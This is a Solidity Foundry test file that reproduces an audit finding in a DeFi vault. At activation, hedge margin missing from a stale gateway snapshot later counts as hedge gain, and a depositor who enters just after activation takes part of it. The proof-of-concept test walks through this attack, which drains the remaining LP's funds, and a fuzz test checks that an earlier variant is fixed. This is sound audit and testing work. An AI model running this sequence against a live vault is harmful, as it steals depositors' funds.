// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {HyperCoreGateway} from "../../src/remote/HyperCoreGateway.sol";
import {RemoteBase} from "./RemoteBase.sol";

/// @notice Audit finding 15 (.solidity-auditor/runs/20261223-030250/full-report.md): activation used to add the
///         operator's margin to the share price, so a deposit just before it and a redemption just after took a part.
///         Finding 4's fix books what the gateway shows at activation as the operator's. But the gateway shows the
///         hedge account as it was up to `maxStateAge` ago: margin sent after that snapshot isn't in it, and comes in
///         with the next one as if the hedge had earned it.
/// @dev Each test starts just before activation, with one LP in the vault.
contract ActivationSharePriceTest is RemoteBase {
    address internal attacker = makeAddr("attacker");

    function setUp() public override {
        super.setUp();
        // RemoteBase's vault is active already: put one that isn't in its place, on a gateway of its own
        gateway = new HyperCoreGateway(owner, creForwarder, relayer, PERP_INDEX, DEX);
        vault = _newVault();
        vm.startPrank(owner);
        gateway.setAccount(address(vault));
        gateway.setHedgeAccount(hedge);
        vault.setMarketAllowed(market, true);
        vm.stopPrank();
        _deposit(lp, LP_DEPOSIT);
    }

    // ─── proof of concept: these pass on the vulnerable contract ──────────

    /// @dev HyperCore has known the hedge account for long, so `coreUserExists` is true. The operator funds it and
    ///      activates before the relayer's next heartbeat.
    function test_poc_aDepositorTakesTheMarginThatActivationMissed() public {
        core.forceDexBalance(hedge, 0);
        _post(0);
        core.forceDexBalance(hedge, CORE_MARGIN);
        vm.prank(owner);
        vault.activateCore(0);
        assertEq(vault.coreMargin(), 0, "the margin is on HyperCore, but nobody booked it");

        _deposit(attacker, LP_DEPOSIT);
        _post(0);
        assertEq(vault.hedgeGain(), CORE_MARGIN, "all of it counts as earned by a hedge that never traded");

        assertApproxEqAbs(_leave(attacker), LP_DEPOSIT + CORE_MARGIN / 2, 1, "the attacker leaves with half the margin");
        assertApproxEqAbs(
            vault.maxWithdraw(lp), LP_DEPOSIT - CORE_MARGIN / 2, 1, "paid with the USDC of the LP who stayed"
        );
    }

    // ─── the attack in the report ─────────────────────────────────────────

    /// @dev Closed by finding 4's fix: with the margin in the snapshot, activation books all of it as the operator's.
    function testFuzz_depositBeforeActivation_getsNoneOfTheMargin(uint256 deposit, uint64 margin) public {
        deposit = bound(deposit, 1e6, 1000 * LP_DEPOSIT);
        margin = uint64(bound(margin, 1, 1000 * CORE_MARGIN));
        core.forceDexBalance(hedge, margin);
        _post(0);

        _deposit(attacker, deposit);
        vm.prank(owner);
        vault.activateCore(0);
        assertLe(_leave(attacker), deposit, "the attacker takes some of the margin");
        assertApproxEqAbs(vault.maxWithdraw(lp), LP_DEPOSIT, 1, "the LP can't leave with its whole deposit");
    }

    // ─── helpers ──────────────────────────────────────────────────────────

    /// @dev Redeem all that the vault can pay right now.
    function _leave(address who) internal returns (uint256 out) {
        uint256 shares = vault.maxRedeem(who);
        vm.prank(who);
        out = vault.redeem(shares, who, who);
    }
}
